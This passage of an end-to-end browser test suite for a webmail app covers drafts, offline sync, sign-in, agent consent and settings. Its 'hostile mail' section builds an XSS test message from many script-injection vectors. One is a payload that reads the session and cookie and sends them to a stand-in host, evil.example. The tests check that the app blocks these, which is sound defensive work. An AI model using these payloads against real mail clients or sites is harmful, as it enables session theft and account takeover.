  await post('event', { type: 'senderReplaced', accountId: 1, wanted: 'hello@lumen.example', used: 'alex@lumen.example' });
  await said('was sent from alex@lumen.example, not from hello@lumen.example');
  await page.waitForTimeout(1500);
  await w.click('.toast button[title="Dismiss"]');
  await w.gone('.toast.on');
});

await step('a newer version is said once in a browser, too, and what it brought is there to read', async () => {
  await post('call', { command: 'settings_set', args: { key: 'lastVersion', value: '0.7.0' } });
  await page.goto(url);
  await w.click('.toast button', 'See what’s new');
  await w.sees('.page h1', 'Envelope');
  await w.sees('.of-version');
  await w.sees('.of-app', /\d+\.\d+\.\d+/);
  await picture(page, 'whats-new');
  await w.key('Escape', 'Escape');
  await w.place('inbox');
  const again = async () => {
    await page.reload();
    await nth(4);
    await page.waitForTimeout(900);
    return page.locator('.toast.on', { hasText: 'Envelope was updated to' }).count();
  };
  same(await again(), 0, 'said again');
  // Another device may have a newer one: that is not taken back by this page.
  await post('call', { command: 'settings_set', args: { key: 'lastVersion', value: '99.0.0' } });
  same([await again(), (await post('call', { command: 'settings_get', args: {} })).ok.lastVersion], [0, '99.0.0'], 'with an older page');
});

await step('a draft is written, saved and there after loading the page again', async () => {
  const name = 'Minutes of the meeting';
  await w.place('inbox');
  await w.write('', name);
  await post('forget-requests');
  await w.click('.writer .words');
  await w.type('Kept on the way');
  await until(async () => (await commands()).includes('save_draft'), 'no draft was saved');
  await page.waitForTimeout(400);
  // The last words, too, though the page goes before they are saved.
  await w.type(' to the last word');
  await page.reload();
  await nth(4);
  await until(async () => (await drafts(name))[0]?.data.html.includes('to the last word'), async () => `what is kept: ${(await drafts(name))[0]?.data.html}`);
  // It is still being written.
  await until(async () => (await w.words(OWN)).includes('Kept on the way to the last word'), 'it is not open any more');
  await w.key('Escape', 'Escape');
  await w.gone('.writer .about');
  await w.key('g', 'd');
  await w.rowSees(name);
  await w.place('inbox');
});

group = 4;
await step('last words that did not get through as the page went: the next page saves them, once, and over nothing newer', async () => {
  const name = 'Written on the way out';
  const texts = async () => (await drafts(name)).map((d) => d.data.html);
  const noted = () => page.evaluate(() => Object.keys(localStorage).filter((k) => k.startsWith('envelope-saving-')).length);
  await w.write('', name, 'Kept');
  await until(async () => (await texts())[0]?.includes('Kept') && (await noted()) === 0, 'no draft was saved');
  await post('state', { deaf: 'save_draft' });
  await w.type(' to the last word');
  await page.goto(`${url}/privacy`);
  truth(!(await texts())[0].includes('last word'), 'the server heard them after all');
  await post('state', { deaf: null });
  await page.goto(url);
  await until(async () => (await texts())[0].includes('to the last word'), async () => `what is kept: ${await texts()}`);
  same((await texts()).length, 1, 'drafts of it');
  await until(async () => (await noted()) === 0, 'it is still noted');

  // Found by the next page only the day after: what the server has meanwhile counts, unless it is older.
  const { id, data } = (await drafts(name))[0];
  const person = await page.evaluate(() => fetch('/api/session').then((r) => r.json()).then((s) => s.user.id));
  const later = async (args, hours) => {
    await page.goto(`${url}/privacy`);
    await page.evaluate(([name, saving]) => localStorage.setItem(name, saving), [`envelope-saving-${person}:k${hours}`, JSON.stringify({ key: `k${hours}`, args, at: Date.now() - hours * 3600_000 })]);
    await page.goto(url);
    await until(async () => (await noted()) === 0, 'it is still noted');
    await nth(4);
    await quiet();
    await page.waitForTimeout(700);
  };
  await later({ id, data: { ...data, html: '<p>Older than the last words</p>' }, upload: false }, 24);
  same((await texts()).map((x) => x.includes('to the last word')), [true], 'what was written since');
  await later({ id: 987654, data: { ...data, html: '<p>Sent long ago</p>' }, upload: false }, 25);
  same((await texts()).length, 1, 'a draft that was sent since came back');
  await later({ id, data: { ...data, html: '<p>Newer than what the server has</p>' }, upload: false }, -1);
  same((await texts()).map((x) => x.includes('Newer than')), [true], 'what the server does not have');
  await post('call', { command: 'delete_draft', args: { id } });
  await w.gone('.writer .about');
});

await step('a file goes to the server and comes back as an attachment', async () => {
  await w.write();
  const [chooser] = await Promise.all([page.waitForEvent('filechooser'), w.click('.writer .acts .icon[title^="Attach"]')]);
  const dot = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
  await chooser.setFiles([{ name: 'plan.txt', mimeType: 'text/plain', buffer: Buffer.from('hello') }, { name: 'dot.png', mimeType: 'image/png', buffer: dot }]);
  await w.sees('.writer .file:not(.comes)', 'plan.txt');
  // A picture shows what it is.
  await w.sees('.writer .file:not(.comes):has(img)', 'dot.png');
  truth((await state()).requests.some((r) => r.path === '/api/files' && r.query.includes('plan.txt')), 'the file was not sent');
  await discard();
});

// ----- without a network -------------------------------------------------------------------------------

await step('without a network: reading goes on, changes wait, and arrive once', async () => {
  expected = NOBODY;
  await nth(4);
  await quiet();
  await context.setOffline(true);
  const gone = await nth(2);
  await w.open(gone);
  same(await page.locator(`${PAGE} .not-here`).count(), 0, 'what is missing of it');
  await post('forget-requests');
  await w.key('e');
  // With that it was read, perhaps for the first time.
  await w.sees('.lens', /Offline, \d changes?/);
  await picture(page, 'offline');
  await w.rowGone(gone);
  same((await commands()).filter((c) => /archive|move/.test(c)), [], 'the server heard of it offline');
  await w.key('Escape');
  await w.click('.lens');
  await w.sees('.card', /changes? (is|are) saved when you’re back online/);
  await w.key('Escape');
  // What is not here is not said to be nowhere; the rest comes by itself.
  const found = () => page.locator('.row.letter', { hasText: 'checklist' }).count();
  await w.key('/');
  await w.type('checklist');
  await w.sees('.list .label', 'On this device');
  await until(found, 'what is here is not found');
  const here = await found();
  await w.key('Escape', 'Escape', '/');
  await w.type('nowhere to be found');
  await w.sees('.empty', 'Not available offline');
  await w.key('Escape', 'Escape', '/');
  await w.type('checklist');
  await w.sees('.list .label', 'On this device');
  same((await page.locator('.toast.on').allInnerTexts()).filter((x) => /connection|reached/.test(x)), [], 'said in toasts, too');
  await context.setOffline(false);
  await until(async () => (await count(/archive|move/)) === 1, 'the change did not arrive', 15000);
  await page.waitForTimeout(600);
  same(await count(/archive|move/), 1, 'times it arrived');
  await until(async () => !/ffline|connection/.test(await w.words('.lens')), 'the notice stayed');
  await w.gone('.list .label', 'On this device');
  await until(async () => (await found()) > here, 'the rest did not come');
  await w.key('Escape', 'Escape');
  await w.place('inbox');
  await nth(4);
  truth(!(await listed(gone)), 'it came back into the list');
});

await step('done without a network, and the first answer is a no: only one of ours counts, and no words are lost', async () => {
  expected = /ERR_INTERNET_DISCONNECTED|ERR_FAILED|Failed to load|40[03]/;
  await context.setOffline(true);
  await w.open(await nth(2));
  await post('forget-requests');
  await w.key('e');
  await w.sees('.lens', /Offline, \d changes?/);
  await w.write('', 'Refused', 'A long letter nobody wants to write twice');
  await w.key('Escape');
  await w.gone('.writer .about');
  // Somebody's proxy first; then the draft is refused for good.
  await post('state', { refuse: { command: '(archive|move)_.*', status: 403, times: 1 } });
  await context.setOffline(false);
  await until(async () => (await count(/^(archive|move)_/)) === 0 && !(await state()).refuse, 'it was not asked', 15_000);
  await post('state', { refuse: { command: 'save_draft', status: 400, times: 1, body: { kind: 'invalid', message: 'That file is gone.' } } });
  await until(async () => (await count(/^(archive|move)_/)) === 1, 'the change is lost', 15_000);
  await said('That file is gone.');
  await until(async () => (await editor().innerText().catch(() => '')).includes('A long letter'), 'the letter is lost');
  // Written on in, it becomes a draft after all, and one only.
  await w.click(OWN);
  await w.key('Control+End');
  await w.type(' again');
  await until(async () => (await drafts('Refused')).length === 1, 'it is not saved');
  await page.waitForTimeout(700);
  same([(await drafts('Refused')).length, await page.locator('.toast.on', { hasText: 'deleted' }).count()], [1, 0], 'drafts of it, and what is said');
  await discard();
});

await step('without a network the page opens again, with the mail and what waits', async () => {
  expected = NOBODY;
  await page.evaluate(() => navigator.serviceWorker.ready.then(() => true));
  await page.reload();
  await nth(4);
  await quiet();
  await page.waitForTimeout(1200);
  await context.setOffline(true);
  const gone = await nth(3);
  await w.open(gone);
  await w.key('e');
  await page.waitForTimeout(1200);
  await page.reload();
  // It comes back to where one was, so the first ones may lie above what one sees.
  await page.locator(LETTER).filter({ visible: true }).first().waitFor({ timeout: 10000 });
  await nth(4);
  truth(!(await listed(gone)), 'the change is forgotten after loading again');
  await post('forget-requests');
  await context.setOffline(false);
  await until(async () => (await count(/archive|move/)) === 1, 'the change did not arrive', 15000);
});

await step('the server starts anew: everything is asked again, and events go on', async () => {
  expected = NOBODY;
  await post('restart');
  await until(async () => (await state()).streams > 0, 'no stream came back', 15000);
  await page.waitForTimeout(500);
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
  await post('call', { command: 'move_threads', args: { threadIds: [ok.items[1].id], toRole: 'archive', toFolderId: null, target: { kind: 'role', role: 'archive' } } });
  await w.rowGone(ok.items[1].subject);
});

// ----- two tabs ----------------------------------------------------------------------------------------------
group = 5;

await step('a server that takes its time: what is kept here shows at once, and a new device is told what it waits for', async () => {
  await quiet();
  await page.waitForTimeout(400);
  await post('state', { delay: 5000 });
  const start = Date.now();
  await page.reload();
  await page.locator(LETTER).first().waitFor({ timeout: 4500 });
  truth(Date.now() - start < 4000, `it took ${Date.now() - start} ms`);
  const { page: p, w: h, context } = await person();
  await post('state', { delay: 0 });
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await post('state', { delay: 2500 });
  await p.goto(url);
  await p.getByRole('status').filter({ hasText: 'Opening your mailbox…' }).waitFor();
  await picture(p, 'opening');
  await p.locator(LETTER).first().waitFor({ timeout: 30_000 });
  await h.gone('.opening');
  await post('state', { delay: 0 });
  await context.close();
});

await step('two tabs: what one does the other shows, settings too', async () => {
  const other = watch(await context.newPage());
  const o = new Hand(other);
  await other.goto(url);
  await nth(4, o);
  await page.bringToFront();
  const gone = await nth(1);
  truth(await listed(gone, o), 'the tabs show different lists');
  await w.open(gone);
  await w.key('e');
  await other.bringToFront();
  await o.rowGone(gone);
  await page.bringToFront();
  await w.settings('Appearance');
  await w.click('.page.sets .seg button', 'Dark');
  await until(async () => (await other.evaluate(() => document.documentElement.dataset.theme)) === 'dark', 'the other tab stayed light');
  await w.click('.page.sets .seg button', 'Light');
  await w.key('Escape', 'Escape');
  await w.place('inbox');
  await other.close();
});

await step('an address of its own leads to a letter', async () => {
  const [item] = (await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'archive' }, filter: {}, search: null, offset: 0, limit: 5 } } })).ok.items;
  const other = watch(await context.newPage());
  const o = new Hand(other);
  await other.goto(`${url}/?open=thread&id=${item.id}`);
  await until(async () => (await other.locator(`${PAGE} h1`).count()) > 0 && (await subject(o)) === item.subject, 'it does not open');
  same(new URL(other.url()).search, '', 'the address afterwards');
  await other.close();
});

// ----- hostile mail ------------------------------------------------------------------------------------------------

// Laid out it is shown in a frame, and what people write is made anew out of elements of ours.
for (const [how, before, after] of [['laid out', '<table bgcolor="#fff" width="600"><tr><td>', '</td></tr></table>'], ['as people write', '', '']]) {
  await step(`hostile mail, ${how}, reaches neither the page, the session nor the API`, async () => {
    expected = /Blocked|Refused|violates|sandbox|Content Security Policy|ERR_/i;
    const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
    const item = ok.items[before ? 0 : 1];
    const { ok: detail } = await post('call', { command: 'thread', args: { id: item.id } });
    const message = detail.messages.at(-1);
    const attack = "try{top.pwned=1}catch(e){};try{parent.pwned=1}catch(e){};fetch('/api/session').then(r=>r.text()).then(t=>{new Image().src='https://evil.example/'+encodeURIComponent(t+document.cookie)})";
    const style = before ? '<link rel="stylesheet" href="/api/files/x"><style>@import url(/api/session); body { background: url(/api/devices) }</style>' : '';
    await post('mail', {
      id: message.id,
      html: `<html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="1;url=https://evil.example/refresh"><script>${attack}</script></head>
      <body onload="${attack}">${before}<p id="hostile">You have won.</p>
      <img src="x" onerror="${attack}"><img src="/api/session/sign-out"><img src="/api/attachments/1">
      <svg onload="${attack}"><script>${attack}</script><a xlink:href="javascript:${attack}"><text>svg</text></a></svg>
      <iframe src="/api/session"></iframe><iframe srcdoc="<script>${attack}</script>"></iframe><object data="/api/session"></object><embed src="/api/session">
      ${style}
      <form id="f" action="/api/session/sign-out" method="post"><button id="press">Claim</button><input name="q" type="password"></form>
      <a id="js" href="javascript:${attack}">claim here</a> <a id="own" href="${url}/api/session/sign-out">ours</a> <a id="ok" href="https://evil.example/page">theirs</a>
      <template><img src=x onerror="${attack}"></template><math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${attack}&gt;"></table></math>${after}</body></html>`,
    });
    // In a browser that has not read it yet: it fetches the first ones as soon as it is there.
    const { page, w, context } = await another();
    await context.route('https://evil.example/**', (r) => r.abort());
    const leaks = [];
    page.on('request', (r) => r.url().includes('evil.example') && leaks.push(r.url()));
    await w.row(item.subject).click();
    const last = page.locator(`${PAGE} .said`).last();
    const framed = async () => (await last.locator('iframe').count()) > 0;
    await until(async () => (await last.innerText()).includes('You have won.') || ((await framed()) && (await last.frameLocator('iframe').locator('body').innerText().catch(() => '')).includes('You have won.')), 'the mail does not show');
    same(await framed(), !!before, 'shown in a frame');
    const words = (await framed()) ? last.frameLocator('iframe') : last;
    await post('forget-requests');
    for (const name of ['Claim', 'claim here', 'svg', 'ours']) {
      const it = words.getByText(name, { exact: true });
      if (await it.count()) await it.first().click({ timeout: 1500 }).catch(() => {});
      for (const p of context.pages()) if (p !== page) await p.close();
    }
    await page.waitForTimeout(1800);
    same(await page.evaluate(() => window.pwned ?? null), null, 'a script of the mail ran');
    same(leaks.filter((u) => !u.endsWith('/page')), [], 'addresses it reached');
    same(new URL(page.url()).origin, url, 'where the page is');
    same(await page.evaluate(() => document.cookie), '', 'the cookie, read by a script');
    same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 200, 'the session');
    const { requests } = await state();
    same(requests.filter((r) => /devices|attachments\/1$/.test(r.path) || (/sign-out/.test(r.path) && r.method !== 'GET')), [], 'requests of ours it made');
    if (await framed()) {
      const sandbox = await last.locator('iframe').getAttribute('sandbox');
      truth(!/allow-scripts/.test(sandbox) || !/allow-same-origin/.test(sandbox), `the frame may run scripts with our origin: ${sandbox}`);
    }
    await context.close();
  });
}

// ----- the session ends --------------------------------------------------------------------------------------------------

await step('the session ends while a message is written: it is there after signing in again', async () => {
  expected = /401/;
  await w.write('', undefined, 'Not to be lost');
  await post('expire');
  await w.type(' at all');
  await page.getByRole('heading', { name: 'Sign in again' }).waitFor({ timeout: 8000 });
  await picture(page, 'again');
  await button('Sign in with a passkey').click();
  await page.locator('.sign-in-again').waitFor({ state: 'detached' });
  truth((await w.words(OWN)).includes('Not to be lost at all'), 'the text is gone');
  await until(async () => (await commands()).includes('save_draft'), 'it is not saved after signing in again', 8000);
  await discard();
});

/** From the menu of the accounts to the page of a provider's mailbox. */
async function addMailbox(name, p = page, h = w) {
  await p.goto(url);
  await h.sees('.lens');
  await h.place('inbox');
  await nth(2, h);
  await h.click('.lens');
  await h.item('Add account');
  await h.click('.joins .from-whom button', name);
}

await step('pop-ups are blocked: this tab goes to the provider, and comes back with the mailbox', async () => {
  await addMailbox('Google');
  await page.evaluate(() => (window.open = () => null));
  await button('Sign in with Google').click();
  await page.getByRole('link', { name: 'Allow' }).click();
  // Back where it was added.
  await w.sees('.page h1', 'Accounts');
  await said('its mail is coming in');
  same(await page.evaluate(() => Object.keys(sessionStorage).filter((k) => /connect/.test(k))), [], 'what the tab kept of it');
  await page.reload();
  await w.sees('.acc-head');
  await page.waitForTimeout(600);
  same(await page.locator('.toast.on', { hasText: 'its mail is coming in' }).count(), 0, 'told twice');
  await w.key('Escape', 'Escape');
  await w.place('inbox');
});

await step('under a finger it is this tab, too; saying no there is no error', async () => {
  const { page: p, w: h, context } = await person({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST', body: '{"mail":false}' }));
  await p.goto(url);
  await h.click('.first .from-whom button', 'Google');
  await h.click('.first .push', 'Sign in with Google');
  await p.getByRole('link', { name: 'Cancel' }).click();
  await p.getByText('You sign in on Google’s own page').waitFor();
  same(await p.locator('.says-no').count(), 0, 'errors about it');
  await h.click('.first form .push', 'Sign in with Google');
  await p.getByRole('link', { name: 'Allow' }).click();
  await h.sees(LETTER);
  await h.gone('.first');
  await context.close();
});

await step('a shared mailbox: Microsoft is asked once, in a window or in this tab, and what is wrong with it is said', async () => {
  await post('microsoft');
  await addMailbox('Shared mailbox');
  const address = page.locator('.joins input[type=email]');
  const name = page.getByLabel('Name that recipients see');
  await address.fill('closed@lumen.example');
  await name.fill('Lumen Info');
  await page.keyboard.press('Enter');
  await w.sees('.joins', 'Microsoft asks you once');
  await picture(page, 'shared-mailbox');
  // Saying no is no error, and it can be asked again.
  const go = button('Continue at Microsoft');
  const [popup] = await Promise.all([page.waitForEvent('popup'), go.click()]);
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Cancel' }).click()]);
  await go.waitFor();
  same(await page.locator('.says-no').count(), 0, 'errors about it');
  await page.evaluate(() => (window.open = () => null));
  await go.click();
  await page.getByRole('link', { name: 'Allow' }).click();
  // Back here with an answer: everything is as it was typed, and says what somebody else has to do.
  await w.sees('.says-no', 'may not open closed@lumen.example');
  same([await address.inputValue(), await name.inputValue()], ['closed@lumen.example', 'Lumen Info'], 'what the form has');
  await address.fill('info@lumen.example');
  await button('Add account').last().click();
  await said('its mail is coming in');
  await w.settings('Accounts');
  // It stands open, as it was just added.
  await w.sees('.acc.on', 'info@lumen.example');
  await w.sees('.acc.on', 'opens with');
  await w.key('Escape', 'Escape');
});

group = 6;
await step('the word of the other window is lost: coming back here finds out', async () => {
  await post('no-mail');
  await post('state', { mute: true });
  await page.goto(url);
  await w.click('.first .from-whom button', 'Google');
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Sign in with Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).click();
  await popup.waitForEvent('close');
  await page.bringToFront();
  await page.evaluate(() => window.dispatchEvent(new Event('focus')));
  await w.sees(LETTER);
  await post('state', { mute: false });
  await w.gone('.first');
});

await step('Google becomes one more way to sign in', async () => {
  await w.settings('Envelope account');
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Add Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await page.waitForTimeout(3500);
  await w.sees('.page.sets button', 'Waiting for Google…');
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await w.sees('.page.sets', 'alex@gmail.example');
  await w.key('Escape', 'Escape');
  await w.place('inbox');
});

/** Something is written, and the session ends; returns what was written until the page to sign in came. */
async function endWriting(name) {
  await w.write('', name, 'Not to be lost');
  await post('expire');
  await w.type(' at all');
  await page.getByRole('heading', { name: 'Sign in again' }).waitFor({ timeout: 8000 });
  // It stands behind the page to sign in, where nothing is drawn.
  const written = (await editor().textContent()).split('—')[0].trim();
  truth(written.startsWith('Not to be lost'), `written: ${written}`);
  return written;
}

await step('signed in again at Google, in a window: what was being written is still open', async () => {
  expected = /401/;
  const written = await endWriting('Kept open');
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Sign in with Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await page.waitForTimeout(3500);
  await page.getByText('Waiting for Google…').waitFor();
  await picture(page, 'again-waiting');
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await page.locator('.sign-in-again').waitFor({ state: 'detached' });
  truth((await w.words(OWN)).includes(written), 'the text is gone');
  await discard();
});

await step('signed in again at Google in this tab: it is among the drafts', async () => {
  expected = /401/;
  const written = await endWriting('Kept as a draft');
  await page.evaluate(() => (window.open = () => null));
  await button('Sign in with Google').click();
  await page.getByRole('link', { name: 'Allow' }).click();
  await nth(4);
  await w.key('g', 'd');
  await w.rowSees('Kept as a draft');
  await until(async () => (await commands()).includes('save_draft'), 'the server does not have it', 8000);
  await w.row('Kept as a draft').click();
  await until(async () => (await editor().innerText().catch(() => '')).includes(written), `"${written}" is gone`);
  await w.key('Escape');
  await w.place('inbox');
});

// ----- agents ---------------------------------------------------------------------------------------------------------------

const ask = (over = {}) => {
  const q = { response_type: 'code', client_id: 'https://claude.example/client', redirect_uri: 'https://claude.example/callback', scope: 'mail.read mail.modify mail.send calendar.read', state: 's1', code_challenge: 'x'.repeat(43), code_challenge_method: 'S256', ...over };
  return `${url}/oauth/authorize?${new URLSearchParams(q)}`;
};

await step('an agent asks: who, where to, and nothing allowed in a hurry or by default', async () => {
  const p = watch(await context.newPage());
  await p.goto(ask());
  await p.getByRole('heading', { name: 'Give “Claude” access?' }).waitFor();
  truth((await p.locator('.e-who').innerText()).includes('claude.example'), 'the address is not shown');
  same(await p.evaluate(() => document.activeElement?.tagName), 'H1', 'what has the focus');
  truth(!(await p.getByRole('switch', { name: /^Send mail/ }).isChecked()), 'sending is on by itself');
  truth(await p.getByRole('switch', { name: /^Read mail/ }).isChecked(), 'reading was asked for');
  await p.getByRole('switch', { name: /^Send mail/ }).check();
  await p.getByRole('alert').filter({ hasText: 'hide instructions' }).waitFor();
  await picture(p, 'consent-sending');
  await button('Only read', p).click();
  await picture(p, 'consent');
  // In a small window the whole page scrolls, by the keyboard, too, down to the answer.
  for (const [width, height] of [[390, 844], [1280, 640], [320, 480]]) {
    await p.setViewportSize({ width, height });
    await p.locator('h1').focus();
    // The way down may still be going on, and end after a single press.
    await until(async () => {
      await p.keyboard.press('Home');
      return p.evaluate(() => scrollY === 0);
    }, 'the page does not go to its beginning');
    await until(async () => {
      await p.keyboard.press('End');
      return p.evaluate(() => [...document.querySelectorAll('.e-acts button')].every((b) => b.getBoundingClientRect().bottom <= innerHeight && b.getBoundingClientRect().top >= 0));
    }, `at ${width}x${height} the answers are out of reach`);
    same(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true, `it fits ${width} pixels`);
  }
  await p.setViewportSize({ width: 1440, height: 900 });
  await context.route('https://claude.example/**', (r) => r.fulfill({ body: 'back at the agent' }));
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await p.waitForURL('https://claude.example/callback**');
  const back = new URL(p.url()).searchParams;
  truth(back.get('code') && back.get('state') === 's1', `the answer: ${p.url()}`);
  same((await state()).decision, { scopes: ['mail.read', 'calendar.read'], accounts: null }, 'what it may do');
  await p.close();
});

const sure = (p = page) => p.getByRole('dialog', { name: 'Confirm that it’s you' });
/** Whoever is signed in did so a while ago. */
const longAgo = () => post('state', { stale: Date.now() });

await step('signed in a while ago: an agent is let in only after signing in once more', async () => {
  expected = /403/;
  await longAgo();
  const p = watch(await context.newPage());
  const notes = ask({ client_id: 'https://notes.example/client', redirect_uri: 'https://notes.example/callback' });
  await p.goto(notes);
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await sure(p).waitFor();
  await p.waitForTimeout(400);
  await picture(p, 'confirm');
  await sure(p).getByRole('button', { name: 'Cancel' }).click();
  await sure(p).waitFor({ state: 'detached' });
  same([await p.getByRole('alert').count(), await button('Allow', p).isEnabled()], [0, true], 'errors, and whether it can be asked again');
  await context.route('https://notes.example/**', (r) => r.fulfill({ body: 'back at the agent' }));
  await button('Allow', p).click();
  // The keys are this page's: another one of the same browser has none.
  const keys = await context.newCDPSession(p);
  await keys.send('WebAuthn.enable');
  const { authenticatorId } = await keys.send('WebAuthn.addVirtualAuthenticator', {
    options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true },
  });
  for (const credential of (await main.keys.send('WebAuthn.getCredentials', { authenticatorId: main.authenticatorId })).credentials) await keys.send('WebAuthn.addCredential', { authenticatorId, credential });
  await sure(p).getByRole('button', { name: 'Sign in with a passkey' }).click();
  await p.waitForURL('https://notes.example/callback**');
  truth(new URL(p.url()).searchParams.get('code'), `the answer: ${p.url()}`);
  // It comes back for more. What it was given is the measure: single mailboxes do not become all of them.
  await p.goto(notes);
  await p.getByText('So far it may use: All mailboxes.').waitFor();
  await p.getByRole('switch', { name: /^All mailboxes/ }).uncheck();
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await p.waitForURL('https://notes.example/callback**');
  await p.goto(notes);
  await p.getByText('So far it may use: alex@').waitFor();
  truth(!(await p.getByRole('switch', { name: /^All mailboxes/ }).isChecked()), 'all mailboxes are ticked again');
  await picture(p, 'consent-again');
  await p.close();
});

await step('an agent asks somebody who is not signed in: that comes first, then the question', async () => {
  const { page: p, context } = await person();
  await p.goto(ask());
  const google = button('Sign in with Google', p);
  await google.waitFor();
  truth(await google.evaluate((b) => b.getBoundingClientRect().bottom <= innerHeight), 'the page to sign in is out of sight');
  same(await p.locator('main').count(), 1, 'pages shown');
  same(await p.locator('.e-about').count(), 0, 'talk about Envelope');
  await google.click();
  await p.getByRole('link', { name: 'Allow' }).click();
  await p.getByRole('heading', { name: 'Give “Claude” access?' }).waitFor();
  await context.close();
});

await step('an agent nobody vouches for, refused', async () => {
  const p = watch(await context.newPage());
  await p.goto(ask({ client_id: 'unknown', redirect_uri: 'http://127.0.0.1:9999/cb' }));
  await p.getByText('Nobody has confirmed this name').waitFor();
  await p.getByText('A program on this computer').waitFor();
  await context.route('http://127.0.0.1:9999/**', (r) => r.fulfill({ body: 'back' }));
  await button('Don’t allow', p).click();
  await p.waitForURL('http://127.0.0.1:9999/cb**');
  same(new URL(p.url()).searchParams.get('error'), 'access_denied', 'the answer');
  await p.close();
});

await step('the page that asks shows nothing inside another page', async () => {
  expected = /frame-ancestors|X-Frame-Options|Refused/;
  const p = watch(await context.newPage());
  await context.route('https://claude.example/**', (r) => r.fulfill({ contentType: 'text/html', body: `<iframe id="f" src="${ask()}" width="800" height="600"></iframe>` }));
  await p.goto('https://claude.example/trap').catch(() => {});
  await p.waitForTimeout(1200);
  same(await p.frameLocator('#f').getByRole('button', { name: 'Allow' }).count(), 0, 'buttons in the frame');
  await p.close();
});

await step('Settings: the agent, what it did, a token shown once, and removing them', async () => {
  await w.settings('Assistant');
  const claude = page.locator('.fold', { has: page.locator('.fold-head', { hasText: 'Claude' }) });
  await claude.waitFor();
  await w.sees('.page.sets', `${url}/mcp`);
  await claude.locator('.fold-head').click();
  await claude.getByText('Read mail').waitFor();
  await claude.getByText('Searched for "invoice"').waitFor();
  await picture(page, 'agents');
  await button('Make a token').click();
  await page.getByLabel('What it is for').fill('Backup script');
  await page.waitForTimeout(400);
  await picture(page, 'token');
  await w.click('.of-token .push', 'Make a token');
  await until(async () => /^env_/.test((await w.words('.once code')).trim()), 'no token');
  // Shown once: whoever comes back does not see it again.
  await w.settings('Reading');
  await w.settings('Assistant');
  await w.sees('.fold-head', 'Backup script');
  same(await page.locator('.once code').count(), 0, 'tokens still shown');
  await w.click('.fold-head', 'Claude');
  await claude.getByRole('button', { name: 'Remove' }).click();
  await w.click('.question button', 'Remove');
  await claude.waitFor({ state: 'detached' });
});

await step('Settings: name, passkeys, devices and notifications', async () => {
  await w.settings('Envelope account');
  const name = page.locator('.page.sets input[aria-label="Name"]');
  await name.fill('Alex M.');
  await name.press('Enter');
  await said('Saved');
  await w.sees('.opt', 'Added');
  await w.sees('.opt', 'This device');
  await picture(page, 'account');
  await w.settings('Notifications');
  await w.sees('.page.sets', 'Notifications on this device');
  await w.settings('Writing');
  await w.sees('.page.sets', 'Open e-mail links in Envelope');
  await w.settings('Appearance');
  same(await page.getByText('Start with').count(), 0, 'settings only a desktop has');
  await w.key('Escape', 'Escape');
});

await step('Settings: whoever may invite makes a link for one person, sees who comes with it, and takes one back', async () => {
  // Most people may not, and see nothing of it.
  await w.settings('Envelope account');
  same(await w.count('.row.set', 'Invite someone'), 0, 'inviting without leave');
  await w.key('Escape', 'Escape');
  await post('may-invite');
  await w.settings('Invite someone');
  await context.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: url });
  // Nothing comes of it: the button is there again.
  expected = /500/;
  await page.route('**/api/invites', (r) => (r.request().method() === 'POST' ? r.fulfill({ status: 500, contentType: 'application/json', body: '{"kind":"internal","message":"Not now."}' }) : r.continue()));
  await w.click('.makes');
  await said('Not now.');
  await w.gone('.invitation');
  await page.unroute('**/api/invites');
  await w.click('.makes', 'Make a link');
  await w.sees('.invites', 'For one person, until');
  await picture(page, 'invite');
  const code = await w.words('.invites code');
  truth(/^[0-9a-z]{4}(-[0-9a-z]{4}){2}$/.test(code), `the code: ${code}`);
  await w.click('.invites .push', 'Copy link');
  const link = await page.evaluate(() => navigator.clipboard.readText());
  same(link, `${url}/?invite=${code}`, 'what is copied');
  // Somebody opens it in a browser of their own, and has an account.
  const comes = async (name) => {
    const p = await person();
    await p.page.goto(link);
    same(await p.page.getByLabel('Invite code').inputValue(), code, 'the code of the link');
    await p.page.getByLabel('Your name').fill(name);
    await button('Create account with a passkey', p.page).click();
    return p;
  };
  const ben = await comes('Ben Carter');
  await ben.page.getByRole('heading', { name: 'Write down your recovery code' }).waitFor();
  await ben.context.close();
  await page.evaluate(() => dispatchEvent(new Event('focus')));
  await w.sees('.opt', 'Ben Carter');
  await w.gone('.invitation');
  // It was for one person.
  expected = /403/;
  const late = await comes('Kim Late');
  await late.page.getByRole('alert').filter({ hasText: 'already been used' }).waitFor();
  await late.context.close();
  // One more, and another: the first now waits below, without its link.
  await w.click('.makes', 'Make a link');
  await w.sees('.invites', 'For one person, until');
  await w.click('.adds .link', 'Another link');
